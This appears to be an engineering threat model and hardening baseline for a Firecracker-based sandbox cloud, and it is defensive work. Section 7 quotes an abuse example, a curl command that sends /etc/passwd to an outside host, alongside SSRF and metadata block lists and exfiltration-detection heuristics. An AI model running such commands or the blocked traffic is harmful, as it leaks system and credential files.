# DaytoNah Security & Threat Model

**Author:** Engineering Lead
**Date:** May 2026
**Scope:** Production sandbox cloud built on Scaleway bare metal + Firecracker microVMs
**Workload assumption:** Hostile. Tenants run AI agents and arbitrary user-supplied code; we treat every guest as adversarial from the first instruction it executes.

This document is the source of truth for the threat model and the v1 security baseline. It is deliberately exhaustive so that subsequent design docs (networking, control plane, observability) can reference a single set of agreed assumptions. CVE references and external sources are inline.

---

## 1. Threat Actors and Assets

### 1.1 Adversaries

| # | Actor | Motivation | Realistic capability |
|---|-------|-----------|----------------------|
| A1 | **Malicious sandbox tenant** | Mining, abuse, lateral movement, escape to host | Full root inside guest userland; can execute crafted ELF / wasm / Python; can speak to vsock; can fuzz any virtio device. |
| A2 | **Compromised AI agent** | Same as A1 but driven by an LLM that has been prompt-injected or jailbroken — may be unwitting. | Same as A1 but typically slower and noisier; can be tricked into exfiltrating its own credentials. |
| A3 | **Network attacker** | Eavesdrop control plane, hijack tenant API tokens, abuse public ingress | Can probe `*.daytonah.app`, attempt TLS downgrade, replay tokens. |
| A4 | **Insider / operator** | Curiosity, fraud, coercion | Has SSH to bastion, has admin API key, can read Postgres. The blast-radius limiter is procedure + audit, not technology. |
| A5 | **Supply-chain attacker** | Long game: poison a base image, a Rust crate, or a CI runner so future tenants get a backdoored guest kernel | Can submit PRs, can compromise an upstream dep, can typosquat a crate. |
| A6 | **Resource abuser** | Free compute, spam relay, DDoS reflector, CSAM hosting | Same as A1 but motivated by economics / harassment rather than infrastructure compromise. Often automated. |

### 1.2 Assets (in priority order)

1. **Host kernel integrity** — a host compromise = total game over (every co-tenant's data, all secrets in RAM).
2. **Control-plane secrets** — API keys, KMS unwrap keys, Postgres super-user, registry signing keys.
3. **Tenant data at rest and in flight** — code, prompts, model outputs, customer PII inside sandboxes.
4. **Cross-tenant confidentiality** — VM-to-VM isolation (memory, network, disk, side-channels).
5. **Egress reputation** — our IP ranges must not appear on Spamhaus / Stop Forum Spam / Cloudflare reflector lists. Once tainted it takes weeks to clean.
6. **Infrastructure credentials** — Scaleway IAM, registry creds, DNS API tokens, Stripe.
7. **Public ingress integrity** — wildcard TLS, shareable-link tokens.
8. **Availability** — but lower than the rest. We will accept availability hits to preserve confidentiality.

---

## 2. Trust Boundaries

```
+------------------------------------------------------------------------+
|                         PUBLIC INTERNET (untrusted)                    |
+----^-----------------------------------------------------------^-------+
     | TLS                                                       | TLS
     v                                                           v
+----+-------------------+                              +--------+------+
|  Edge proxy / CDN       |                             | Customer API |
|  (Caddy / Traefik)      |                             | (control)    |
+----+--------------------+                              +-------+------+
     | wildcard *.daytonah.app                                  |
     | shareable-link tokens                                    | mTLS over WG
     v                                                           v
+--------------------------------------------------------------+
|            CONTROL PLANE (Postgres + API + scheduler)        |
|            -- holds tenant identity, KMS handles --          |
+----------------------------------+---------------------------+
                                   | mTLS / SPIFFE over WireGuard
                                   v
+------------------------------------------------------------------+
|             BARE-METAL HOST (Scaleway, our trust root)           |
|                                                                  |
|  +-----------------------+   +-----------------------+          |
|  |  Host agent (root)    |   |  Host services        |          |
|  |  jailer-launcher,     |   |  (sshd via WG only,   |          |
|  |  metrics shipper      |   |   journald, nftables) |          |
|  +----+------------------+   +-----------------------+          |
|       | exec(jailer)                                            |
|       v                                                         |
|  +------------------------------------------------------+       |
|  |  Jailer process (root -> uid:gid per VM, chroot,     |       |
|  |  netns, mntns, pidns, seccomp, cgroupv2)             |       |
|  |  +-----------------------------------------------+   |       |
|  |  | Firecracker VMM (Rust, seccomp-bpf, ~5MiB)    |   |       |
|  |  |  +---------------------------------------+   |   |       |
|  |  |  |  KVM (host kernel module)              |   |   |       |
|  |  |  |  +-------------------------------+    |   |   |       |
|  |  |  |  | GUEST KERNEL (minimal, KASLR) |    |   |   |       |
|  |  |  |  |  +------------------------+   |    |   |   |       |
|  |  |  |  |  | TENANT USERSPACE       |   |    |   |   |       |
|  |  |  |  |  | (HOSTILE)              |   |    |   |   |       |
|  |  |  |  |  +------------------------+   |    |   |   |       |
|  |  |  |  +-------------------------------+    |   |   |       |
|  |  |  +---------------------------------------+   |   |       |
|  |  +-----------------------------------------------+   |       |
|  +------------------------------------------------------+       |
+------------------------------------------------------------------+
```

Each `+----+` boundary is a place where the data on either side has different trust. Crossings are enumerated:

- **Tenant userspace -> guest kernel:** classic syscall surface. Mitigated by minimal guest kernel and seccomp inside guest where the workload allows.
- **Guest kernel -> Firecracker VMM:** virtio + KVM ioctls. This is the *primary* escape surface. Defended by Firecracker's small attack surface (~50k LoC Rust, default-deny seccomp on every thread) ([Firecracker design](https://github.com/firecracker-microvm/firecracker/blob/main/docs/design.md)).
- **VMM -> host kernel:** dropped capabilities, jailer chroot, namespaces, KVM is the trust anchor.
- **Host kernel -> host services:** lockdown=confidentiality, no debugfs, no module loading post-boot.
- **Host -> control plane:** mTLS over WireGuard mesh (no plaintext over Scaleway internal switching).
- **Control plane -> public internet:** TLS + token auth; admin endpoints behind IP allowlist + hardware key.

---

## 3. Per-VM Isolation Hardening (Host Side)

Firecracker ships `jailer`, a launcher that does most of the heavy lifting. Production deployments **must** invoke Firecracker via jailer — never bare ([prod-host-setup](https://github.com/firecracker-microvm/firecracker/blob/main/docs/prod-host-setup.md)).

Per-VM jailer config we will use:

- `--id <uuid>` — the VM ID becomes the chroot dir name and (via our launcher) the uid/gid.
- `--uid` / `--gid` — **unique per VM**, allocated from a 100k-wide pool (e.g. 200000–299999). Critical: two VMs sharing a uid means a Firecracker exploit in one can `kill(-1)` the other.
- `--chroot-base-dir /srv/jail` — root-owned, mode 0755, write-protected. Per [CVE-2026-1386](https://www.sentinelone.com/vulnerability-database/cve-2026-1386/), pre-created jailer dirs writable by non-root allow symlink escape during the init copy. Owner=root, no group write.
- `--netns /var/run/netns/vm-<id>` — pre-created network namespace, see §7/§8.
- `--exec-file /opt/firecracker/firecracker` — the binary itself is root:root 0755, on a read-only mount.
- Default jailer behaviour: `chroot`, new mount ns, new pid ns, drops all capabilities except those Firecracker needs (none, in practice; Firecracker drops to no caps after KVM ioctl setup), `no_new_privs`, applies the default seccomp-bpf profile loaded per-thread before any guest code runs.

cgroup v2 limits applied via the launcher (jailer can apply some via `--cgroup` but we manage from the parent for atomic accounting):

```
# /sys/fs/cgroup/daytonah/vm-<id>/
cpu.max               = "<vcpus * 100000> 100000"   # hard cap
cpu.weight            = 100                          # default share
memory.max            = <plan_mem_bytes>
memory.swap.max       = 0                            # no swap
pids.max              = 4096
io.max                = "<major:minor> rbps=... wbps=... riops=... wiops=..."
```

Mount namespace: jailer creates an empty rootfs containing only the chroot copy of `firecracker`, `/dev/kvm`, `/dev/net/tun`, and the API socket. No `/proc`, no `/sys`, no host paths leak.

Network namespace: a freshly created netns per VM. The TAP device is moved into the netns by our launcher before exec'ing jailer. nftables rules are applied from inside that netns (see §7).

Seccomp: Firecracker compiles default profiles at build time (`firecracker_default.json`) covering each thread (vcpu, api, vmm). They allow ~30 syscalls each, with arg filters. Do **not** use `--no-seccomp`. Custom filters only via reviewed PR.

`no_new_privs`: set by jailer; prevents any setuid trick from re-gaining caps. Combined with dropping all bounding-set capabilities, even a kernel bug giving the firecracker process arbitrary syscalls cannot easily regain root.

Reference: AWS runs this configuration at trillions of executions/month for Lambda + Fargate ([NSDI'20 Firecracker paper](https://www.usenix.org/system/files/nsdi20-paper-agache.pdf)).

---

## 4. VMM CVE History

Firecracker has had relatively few security advisories given its scale, but they exist and the **patch cadence matters**. From 2022 through May 2026:

- **CVE-2019-18960** (legacy, but pre-1.0 vsock buffer overflow — historical reminder that virtio code is exploit-prone). Fixed in 0.20.0.
- **2024 serial-console memory exhaustion** — guests writing unbounded data to serial caused the VMM emulation thread to grow without limit (DoS class). Fixed in patch releases ([stack.watch product page](https://stack.watch/product/amazon/firecracker/)).
- **CVE-2026-1386** (Firecracker jailer privilege escalation, May 2026) — symlink TOCTOU during the jailer init copy phase. A local user with write access to a pre-created jail dir can overwrite arbitrary host files when jailer runs as root. Fixed in v1.13.2 / v1.14.x. Mitigation: keep `--chroot-base-dir` root-owned and not writable by anyone else ([Sentinel One advisory](https://www.sentinelone.com/vulnerability-database/cve-2026-1386/)).
- **CVE-2026-5747** (Firecracker virtio init sequence, 2026) — PCI transport did not validate device-status transitions; allowed feature negotiation outside the DRIVER state, queue config writes outside the FEATURES_OK→DRIVER_OK window, re-init after failed reset. Fixed by enforcing the spec'd state machine and setting DEVICE_NEEDS_RESET on activation failure.

Notable host-kernel KVM CVEs that affected microVM hosts in the last ~24 months:

- **CVE-2024-53135** — KVM/VMX Intel PT (Processor Trace) virtualisation hidden behind CONFIG_BROKEN; addresses information leak in PT virtualisation.
- **CVE-2024-47727** — `x86/tdx` MMIO check fix (in-kernel MMIO handling); relevant if confidential-VM features are enabled.
- **CVE-2025-40300 — VMScape** (May 2025) — VM-Exit Stale Branch Prediction. Stale guest branch predictions influence host-side speculative execution after VM exit. Affects Intel Sandy Bridge → Arrow Lake/Lunar Lake, AMD Zen 1–5, Hygon family 0x18. Mitigation: kernel `CONFIG_MITIGATION_VMSCAPE` (Linux 6.18+) issues an IBPB before returning to userspace after a VM exit ([Oracle blog: Spectre v2 mitigations](https://blogs.oracle.com/linux/understanding-spectre-v2-mitigations-on-x86); also referenced via [USN-7933-1](https://ubuntu.com/security/notices/USN-7933-1)).
- **2025 IBPB/ITS class** — IPU 2025.1 / `microcode-20250512+` plus `CONFIG_MITIGATION_ITS` (Linux 6.15+) to fully flush indirect branch predictions.

**Patch policy implication.** Two patch lanes:

- *Host kernel + microcode* — apply within **72 h** of upstream availability for a CVSS ≥ 7 host-affecting CVE. Rolling drain: cordon node, live-migrate or evict tenants, reboot, return to pool. SLO: 100% of fleet patched within 14 days.
- *Firecracker binary* — apply within **7 days** for any advisory. Firecracker can be updated without host reboot; new VMs use the new binary, existing VMs are drained on next stop/start.

We will subscribe to the `firecracker-microvm/firecracker` Security Advisories feed and the kernel.org / Ubuntu USN feeds; an automated job opens a ticket per advisory.

---

## 5. Guest Kernel Hardening

The guest kernel is *our* code (we ship the bzImage in every base template). It runs *inside* a hostile VM and only needs to support the syscalls the workload actually uses. Goals: smallest attack surface against KVM/virtio, smallest set of exposed kernel features to tenants who'd love to find a privesc to *guest* root that helps them attack the VMM.

Build profile (Linux 6.12+ for 2026):

```
# Architecture stripping
CONFIG_PARAVIRT=y
CONFIG_KVM_GUEST=y
# Remove drivers we don't need
# (no PCMCIA, no firewire, no sound, no DRM, only virtio block/net/console/vsock/rng)

# KSPP recommended kernel hardening
CONFIG_RANDOMIZE_BASE=y                # KASLR
CONFIG_RANDOMIZE_MEMORY=y
CONFIG_STACKPROTECTOR_STRONG=y
CONFIG_FORTIFY_SOURCE=y
CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y
CONFIG_INIT_ON_FREE_DEFAULT_ON=y
CONFIG_DEBUG_CREDENTIALS=y
CONFIG_PANIC_ON_OOPS=y                 # crash, don't soldier on
CONFIG_BUG_ON_DATA_CORRUPTION=y
CONFIG_SLAB_FREELIST_HARDENED=y
CONFIG_SLAB_FREELIST_RANDOM=y
CONFIG_SHUFFLE_PAGE_ALLOCATOR=y
CONFIG_RANDSTRUCT_FULL=y
CONFIG_MODULES=n                       # statically link everything
CONFIG_KEXEC=n
CONFIG_HIBERNATION=n
CONFIG_LEGACY_PTYS=n
```

(KSPP recommendations cross-checked with [kspp.github.io](https://kspp.github.io/Recommended_Settings.html) and [kernel-hardening-checker](https://github.com/a13xp0p0v/kernel-hardening-checker).)

Runtime sysctls inside the guest (set by our init):

```
kernel.kptr_restrict=2
kernel.dmesg_restrict=1
kernel.perf_event_paranoid=3            # block perf_event_open() entirely
kernel.unprivileged_bpf_disabled=1
net.core.bpf_jit_harden=2
kernel.yama.ptrace_scope=1              # parent/child only
fs.protected_symlinks=1
fs.protected_hardlinks=1
fs.protected_fifos=2
fs.protected_regular=2
```

`ksmd` is a host-side process; we ensure **KSM is disabled on the host** (per Firecracker prod-host-setup recommending disabling Kernel Samepage Merging to mitigate page-deduplication side-channels). No-op inside guest.

panic-on-oops is on. `panic_on_warn` is **off** by default — too easy for a tenant to find a `WARN_ON()` reachable from userspace and instant-DoS its own VM (which is fine, but creates noise for us). We re-evaluate.

**Trade-off note.** Stripping syscalls (e.g. `CONFIG_USER_NS=n` — disabling user namespaces) breaks Docker-in-sandbox, podman, bubblewrap, npm sandbox, Chromium headless. We **keep** `CONFIG_USER_NS=y` because the workload genuinely needs it (most agentic browsing flows want headless Chrome). We compensate with stronger VMM-side defences. If a future advisory shows user-ns is the easy escape ladder, we revisit per-template.

---

## 6. Host Kernel Hardening

Bare-metal Scaleway. No nested virtualisation. We control GRUB, kernel build, and userspace.

Kernel cmdline:

```
mitigations=auto,nosmt   spectre_v2=on  spec_store_bypass_disable=on
l1tf=full,force          mds=full,nosmt mmio_stale_data=full,nosmt
retbleed=auto            srbds=on       reg_file_data_sampling=on
gather_data_sampling=force
init_on_alloc=1 init_on_free=1
slab_nomerge page_alloc.shuffle=1
randomize_kstack_offset=on
vsyscall=none
lockdown=confidentiality
module.sig_enforce=1
audit=1 audit_backlog_limit=8192
nokaslr=0
```

`mitigations=auto,nosmt` and the per-vuln `nosmt` flags codify our SMT-off stance (see §8). `lockdown=confidentiality` is the strict mode: blocks `/dev/mem`, `/dev/kmem`, kexec, raw IO, and BPF tracing of kernel addresses ([kernel_lockdown(7)](https://man7.org/linux/man-pages/man7/kernel_lockdown.7.html)).

Sysctl (host):

```
# Privilege isolation
kernel.unprivileged_userns_clone=0     # no user-ns for non-root on the host
kernel.unprivileged_bpf_disabled=1
kernel.kexec_load_disabled=1
kernel.modules_disabled=1              # set after fleet boot completes
kernel.dmesg_restrict=1
kernel.kptr_restrict=2
kernel.perf_event_paranoid=3
kernel.yama.ptrace_scope=3             # block PTRACE_ATTACH globally
kernel.sysrq=0
kernel.core_uses_pid=1
fs.suid_dumpable=0
fs.protected_symlinks=1
fs.protected_hardlinks=1
fs.protected_fifos=2
fs.protected_regular=2

# Network
net.ipv4.conf.all.rp_filter=1
net.ipv4.conf.default.rp_filter=1
net.ipv4.icmp_echo_ignore_broadcasts=1
net.ipv4.tcp_syncookies=1
net.ipv6.conf.all.accept_redirects=0
net.ipv4.conf.all.accept_redirects=0
net.ipv4.conf.all.send_redirects=0
net.ipv4.conf.all.accept_source_route=0
net.ipv6.conf.all.accept_source_route=0
```

Other host posture:

- **debugfs unmounted**, `/sys/kernel/debug` not mounted at all.
- **No kexec**, no hibernation. Reboots are real reboots.
- **Module signing enforced** (`module.sig_enforce=1`), and `kernel.modules_disabled=1` set by our `host-finalize` systemd unit once all needed modules are loaded at boot.
- **No `setuid` binaries** in the base host image we don't need (`mount`, `umount`, `su`, `sudo` audited; ideally `sudo` only on bastion).
- **Host SSHD listens only on the WireGuard interface** — never on the public NIC.

References: [KSPP Recommended Settings](https://kspp.github.io/Recommended_Settings.html), [kernel-hardening-checker](https://github.com/a13xp0p0v/kernel-hardening-checker), [Datadog hardening rules](https://docs.datadoghq.com/security/default_rules/def-000-3oj/).

---

## 7. Network Attack Surface (Egress / SSRF / DNS)

Per-VM netns has a tap, a `/30` veth pair to a host-side bridge, and an nftables policy applied from within the netns.

**Default-deny outbound from the VM**, then explicit allow for "the internet, minus things tenants must never reach":

```nft
table inet daytonah_egress {
    chain forward {
        type filter hook forward priority 0; policy drop;

        # Drop SSRF-class destinations
        ip  daddr { 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16,
                    127.0.0.0/8, 169.254.0.0/16, 100.64.0.0/10,
                    198.18.0.0/15, 224.0.0.0/4, 240.0.0.0/4 } drop
        ip6 daddr { ::1/128, fc00::/7, fe80::/10, fd00::/8,
                    ff00::/8 } drop

        # Drop our own VPC / control-plane CIDRs
        ip daddr @daytonah_internal drop

        # Drop scaleway metadata + IMDS-style endpoints
        ip daddr 169.254.42.42 drop                # Scaleway metadata
        ip daddr 169.254.169.254 drop              # AWS-style IMDS

        # Anti-abuse: block outbound spam and reflector ports
        tcp dport { 25, 465, 587 } drop            # SMTP outbound
        udp dport { 19, 53, 123, 137, 138, 161,
                    389, 1900, 11211 } drop        # NTP/DNS amp, SSDP, memcached

        # Per-tenant egress quota (counted, then accept)
        meta mark set ct mark
        accept
    }
}
```

The set `daytonah_internal` is hot-loaded from the control plane and contains:

- All Scaleway VPC subnets we use.
- The WireGuard control mesh (e.g. `100.64.0.0/24`).
- Any internal services (Postgres, registry, KMS proxy).

Sources for the SSRF blocklist: [AWS IMDS defense in depth](https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/), [Wiz SSRF guide](https://www.wiz.io/academy/application-security/server-side-request-forgery), [Datadog IMDS misconfig](https://securitylabs.datadoghq.com/articles/misconfiguration-spotlight-imds/), [Ajitabh SSRF hardening](https://ajitabhpandey.info/2026/04/blocking-metadata-access-a-simple-ssrf-hardening-win/).

**Per-tenant egress quotas** are enforced via cgroup-v2 `bpf` accounting + nftables counters; daily caps, hard kill on overage. This blunts the "agent runs `curl http://victim/?data=$(cat /etc/passwd)` in a loop" abuse pattern and crypto-mining traffic.

**DNS.** We provide tenants with `1.1.1.1` and `1.0.0.1` (or our own Unbound-on-WG resolver) and **log queries at the resolver**. We considered blocking DoH (RFC 8484, port 443 to known DoH endpoints) for exfil prevention; rejected because (a) it breaks legitimate workloads (Chromium, Go modules, npm), (b) trivially circumventable. We instead log resolver hits, alert on bulk NXDOMAIN, alert on encoded subdomain patterns (e.g. base32 segments in label position 1).

---

## 8. Sandbox-to-Sandbox Isolation on the Same Host

Two tenants on the same physical box must not be able to:

1. **Send packets to each other.** Enforced by per-VM netns + nftables `forward` policy that drops anything destined for another `daytonah-vm-*` subnet. Even if a tenant binds the same IP we use for another tenant inside their guest, NAT and routing keep them separate.
2. **Read each other's disk.** Each VM has its own loopback-backed rootfs in chroot; jailer's mount namespace prevents cross-mount.
3. **Read each other's memory.** KSM disabled (`echo 0 > /sys/kernel/mm/ksm/run` and `KSM_ENABLED=false`). Hugepages reset on free.
4. **Side-channel each other.**

### Side-channel posture (the expensive call)

Cross-VM speculation attacks (Spectre v2, L1TF, MDS, MMIO Stale Data, RFDS, GDS, VMScape) generally require *co-residence on the same physical core* via SMT, or specific microarchitectural state retained across VMexit ([Intel sysadmin guidance on transient execution](https://www.intel.com/content/www/us/en/developer/articles/technical/software-security-guidance/best-practices/sysadmin-guidance-transient-execution-side-channel.html), [Red Hat L1TF advisory](https://access.redhat.com/security/vulnerabilities/L1TF)).

**Decision: SMT (hyperthreading) is OFF on every Daytonah host.**

- This matches AWS Lambda/Firecracker fleet posture: "We disable SMT on the Firecracker fleet as a side-channel mitigation." ([Firecracker prod-host-setup](https://github.com/firecracker-microvm/firecracker/blob/main/docs/prod-host-setup.md)).
- Fly.io's Firecracker fleet treats SMT-off similarly. Their default Machines set `smt=false` (the field was renamed from `ht_enabled` in Firecracker 1.0 and defaults to false).
- Greg Kroah-Hartman's stance (covered in [The Register, Oct 2019](https://www.theregister.com/2019/10/29/intel_disable_hyper_threading_linux_kernel_maintainer/)): "if you care about security, disable hyperthreading."
- **Cost:** roughly 30–40% throughput loss on CPU-bound workloads, i.e. our per-host density drops by that amount. We accept this. Untrusted code multi-tenancy without SMT-off is, in our judgement, not defensible.

Additional mitigations layered on top:

- `mitigations=auto,nosmt` on cmdline (covers future as-yet-unnamed transient attacks).
- VMScape mitigation (CONFIG_MITIGATION_VMSCAPE) on Linux 6.18+.
- Microcode auto-updated via Scaleway's BMC + our `intel-microcode` / `amd64-microcode` packages, tracked in inventory.
- Per-vCPU pinning so one tenant can't migrate onto another tenant's recently-used core mid-execution (reduces L1/LLC residue).
- We do **not** schedule two different tenants on the *same physical core* simultaneously (trivially true with SMT off and per-VM pinning).

---

## 9. Control Plane Security

### 9.1 API auth

- **Customer API keys**: format `dn_live_<24 base32>`. Prefix lets us search and revoke by prefix; live/test split prevents accidental prod ops with test keys. Stored as `argon2id` hash in Postgres, with the prefix in cleartext for lookup.
- **Sessions** (dashboard): short-lived JWTs (15 min access, 7-day refresh, refresh-token rotation). Asymmetric (Ed25519) so sandbox-side validation never needs the signing key.
- **Per-key scopes**: `sandboxes:read`, `sandboxes:write`, `templates:write`, `billing:read`, `admin:*`. Default scope on new keys is the minimum the SDK needs.
- **IP allowlists** required for any key with `admin:*` scope.
- **Rate limit**: per-key + per-IP token bucket in Redis; default 60 rpm, configurable up.
- **Audit log**: append-only Postgres table partitioned by month, also streamed to an immutable object store bucket (Scaleway Object Storage with object-lock). Retention 13 months v1, 7 years to be SOC2-friendly.

### 9.2 Secrets storage

Envelope encryption: data keys encrypted with a CMK held in **Scaleway Key Manager** ([Scaleway KMS](https://www.scaleway.com/en/key-manager/)). Application talks to a thin KMS proxy (mTLS) so that no application instance holds the IAM creds for KMS directly — the proxy does, and only the proxy IPs are allowed to call KMS.

For higher-value secrets (registry signing key, root JWT signing key), HashiCorp Vault with auto-unseal (sealed by Scaleway KMS) is the v2 plan.

Per-secret access is logged. Quarterly access reviews.

---

## 10. Inter-Service Trust

Every node (bare-metal host, control-plane VM, edge proxy) joins a **WireGuard mesh** at boot. The wg key is provisioned at host bootstrap and rotated quarterly. All inter-service traffic rides WG; *nothing* rides Scaleway's bare internal network in plaintext.

On top of WG, **mTLS**:

- **v1**: a private CA (smallstep-ca) issues short-lived (24 h) certs to each service via an automated bootstrap-on-WG flow.
- **v2**: SPIFFE IDs via SPIRE, with attestor plugins (host-uuid, k8s if/when we adopt). Workload IDs of the form `spiffe://daytonah.app/host/<hostname>/agent` and `spiffe://daytonah.app/control/api`. Cilium-style mTLS-everywhere, with per-call SVID rotation ([SPIFFE/SPIRE intro](https://spiffe.io/), [Cilium mutual auth](https://docs.cilium.io/en/latest/network/servicemesh/mutual-authentication/mutual-authentication/)).

Host-agent → control-plane API: mTLS over WG, plus an API key signed by the host's WG pubkey. Control plane → host agent: mTLS over WG, signed JWTs issued per-action with 60s expiry (so a stolen capability doesn't last).

---

## 11. In-VM Agent Trust

The in-VM agent (the small daemon we run inside every sandbox to expose `exec`, `fs`, `pty`, `port-forward`) lives **inside the hostile blast radius**. **It must hold zero secret that could be reused outside that sandbox.** This is non-negotiable.

Specifically:

- No tenant API keys.
- No control-plane JWTs.
- No KMS handles.
- No service-account tokens.
- No registry creds.
- No information about *other* tenants or sandboxes — not even existence.

Communication goes over **vsock**. The vsock channel is bound to the VM's CID, which is host-assigned (range 3 to 0xffffffff−1, with 2 reserved for the host) ([Firecracker vsock docs](https://github.com/firecracker-microvm/firecracker/blob/main/docs/vsock.md)). A guest cannot impersonate another CID; the host-side AF_UNIX socket is per-VM in the chroot. Therefore even a fully-compromised in-VM agent only has a private channel to **its own** host-agent counterpart.

The host-side handler for that channel implements a **strict whitelisted protocol** (CBOR-framed, schema-validated):

- `exec(cmd, args, env, cwd, stdin_chan)` — *for the user's terminal* — but never with elevated host privilege.
- `read_file(path)`, `write_file(path, bytes)`.
- `port_forward(guest_port)` — registers a tunnel, returns a token.
- `health_ping()`.

Things explicitly **not** in the protocol: arbitrary host shell-out, host filesystem access, KMS calls, control-plane API calls, peer sandbox lookup. Any unknown opcode logs + closes the channel.

If a tenant escapes to in-VM root and compromises the agent, the worst they get is the ability to send well-formed messages over their own vsock — which gets them exactly what they already had (a way to run code in their own VM).

---

## 12. Public Ingress Security

Wildcard cert for `*.daytonah.app` from a public CA (LE / ZeroSSL via DNS-01 since edge is behind Cloudflare or Scaleway LB). Cert renewal automated, fingerprint pinned in monitoring.

**Default-private:** sandboxes are not exposed to the public internet unless the user explicitly creates a "share" or "preview URL". Otherwise the sandbox port is reachable only over the SDK + vsock proxy.

**Shareable links:** signed token in the URL path (`https://<random>.daytonah.app/...`). Token = HMAC(secret, `<sandbox_id>|<port>|<exp>|<scope>`) base64url-encoded. Server-side revocation list (Redis set with TTL = max link lifetime).

**Probing-resistant 404:** the proxy returns the same generic 404 page whether the subdomain doesn't exist, the token is invalid, or the sandbox is stopped — no oracle for enumeration. Token validation is constant-time.

**Per-token rate limit:** default 30 rps per token at the edge, configurable.

**Header hygiene:** strip `X-Forwarded-*` from the inbound side before re-signing; emit our own. CSP `default-src 'self'` on the dashboard. Strict `Strict-Transport-Security: max-age=63072000; includeSubDomains; preload`.

---

## 13. SSH Security

- **Per-sandbox host key**, generated at first boot, persisted across stop/start in the sandbox's metadata so the user's `known_hosts` works between sessions. Fingerprint shown in the dashboard so the user can verify it on first connect.
- **Pubkey only.** `PasswordAuthentication no`, `PubkeyAuthentication yes`, `ChallengeResponseAuthentication no`.
- **No agent forwarding by default.** `AllowAgentForwarding no` on the in-VM sshd. Users opt in per-sandbox if they need it.
- **No X11 forwarding** by default.
- **Optional jump host** for users who want fixed source-IP egress: a small per-region SSH bastion that rewrites the sandbox SSH connection. Adds auditability and lets us blackhole a misbehaving connection without touching the sandbox.
- **Idle timeout** 30 min default.
- For the **host** sshd (admin access to bare metal): listens only on the WireGuard interface; cert-based auth (smallstep CA), 24h-expiry certs, hardware-token-required for cert issuance for any host with the `prod` label.

---

## 14. Snapshot / Template Supply Chain

Every base image and snapshot is **built in our trusted CI** — never directly from an artifact a user uploaded.

- Base images (rootfs + kernel) are reproducibly built by a pinned pipeline. SBOM generated per image.
- Each image is **signed with cosign** ([Sigstore cosign](https://github.com/sigstore/cosign)), keyless using GitHub OIDC into Sigstore for the public images, key-based with a Vault-stored signing key for private templates. Signature stored alongside the OCI artifact in our registry.
- The host agent **verifies the signature** before pulling an image into a microVM. Unverified artifacts cannot boot.
- SHA-256 of the kernel and rootfs blobs recorded in a tamper-evident log (could be Sigstore Rekor, or an internal append-only Postgres table backed up to immutable storage).

**User-supplied templates:** v1 we accept Dockerfile-style build inputs and **rebuild them in our environment** (so we control the base layers and apply our hardening). We do **not** accept arbitrary pre-built rootfs from users in v1. Scanned for known-bad patterns (Trivy), file-system limits enforced.

---

## 15. Storage Encryption

- **At rest**: NVMe drives encrypted with **LUKS2**, key wrapped by Scaleway KMS, unsealed at boot via a small unattended-unseal helper that authenticates to KMS using the host's WG identity. Keys never written to local disk.
- **Snapshots and rootfs blobs in object storage**: server-side encryption (Scaleway-managed) plus an additional client-side envelope layer (KMS-wrapped data key). So even with a Scaleway-side leak, blobs are still encrypted with a key we hold.
- **Per-tenant rootfs encryption**: deliberately **out of scope for v1**. The Firecracker boundary is the trust boundary; per-tenant LUKS adds key-management complexity without changing the dominant attack surface (which is VMM escape, not "another root on the host reads my blob"). Revisit for regulated tenants.
- **In transit**: TLS for control-plane and dashboard, mTLS over WG for inter-service, vsock (host-only) for VM↔host-agent.
- **Snapshot transfer**: signed S3 PUT/GET URLs, signature includes blob SHA so a tampered blob is detected at the receiving host.

---

## 16. Backups and Key Management

- **Postgres**: pgBackRest to encrypted Scaleway Object Storage, daily full + 5-min incrementals, 30-day retention. Restore drills monthly. Backup encryption key separate from primary CMK.
- **KMS key rotation**: yearly automatic for data-encryption keys; on-demand for any suspected exposure. Old keys retained for decrypt-only.
- **Signing keys** (cosign, JWT): rotated every 90 days; old keys retained in the JWKS for 24 h to allow propagation.
- **Break-glass**: a tightly-held offline shard of the root KMS key, split via Shamir 3-of-5 across the founding team in tamper-evident envelopes. Used only to recover from a total CMK loss event.
- **Backup compliance** (foreshadowing SOC2 / ISO 27001 Annex A.8.13): we already keep encrypted, off-site, periodically restore-tested backups ([Infosecurity Magazine SOC2/ISO27001 backup overview](https://www.infosecurity-magazine.com/blogs/ensuring-backup-compliance-soc2/)).

---

## 17. Insider Threat / Operator Access

Operators are A4 in our actor table; we plan procedurally as much as technically.

- **No shared credentials.** Every operator has their own SSO identity, their own SSH cert, their own API key.
- **No persistent admin SSH** to bare-metal. Access is JIT via a Teleport-like broker (or HashiCorp Boundary): operator opens a ticket, ticket auto-issues a 60-min SSH cert scoped to specific hosts, every session is recorded (input + output) and signed.
- **MFA mandatory** for SSO. Hardware tokens (WebAuthn / YubiKey) required for: admin-API write operations, KMS unwrap calls, signing-key access, prod SSH cert issuance.
- **Two-person rule** (technical, via dual approval) for: deleting a tenant, exporting a tenant's data, rotating the root CMK, deploying a new base image to prod.
- **Automated alerting** on any operator action that touches >1 tenant in <60s (lateral curiosity heuristic).

---

## 18. Abuse Handling

Operating an untrusted-code service guarantees abuse. We plan for it.

- **`abuse@daytonah.app`** monitored 24/7 with a 4h ack SLO.
- **Automated detection**:
  - *Crypto-mining*: cgroup CPU at >95% sustained for 30 min on a sandbox flagged as "interactive AI agent" tier (mismatch with declared workload), or detection of well-known mining pool DNS lookups. References: [Microsoft Security blog cryptojacking](https://www.microsoft.com/en-us/security/blog/2023/07/25/cryptojacking-understanding-and-defending-against-cloud-compute-resource-abuse/), [Sysdig cryptomining detection](https://www.sysdig.com/blog/detecting-cryptomining-attacks-in-the-wild).
  - *Spam*: outbound port 25/465/587 is pre-blocked at nftables (§7); attempts logged and counted; >100 attempts/hour → auto-suspend.
  - *DDoS reflectors*: outbound NTP/DNS/SSDP/memcached pre-blocked; same auto-suspend on attempts.
  - *Fan-out scanning*: >500 distinct destination IPs in 60s → quarantine.
- **CSAM**: hash-matching at the storage layer using PhotoDNA / Microsoft's CSAM tool **deferred to v2** as it requires a legal review and a reporting workflow with NCMEC. Flagged in the v1 risk register with a clear escalation path: any human report → immediate manual takedown + legal triage.
- **Auto-suspend** drops the sandbox into a frozen state (filesystem readable for forensics, no compute, no network) and pages the on-call.

---

## 19. Compliance Posture

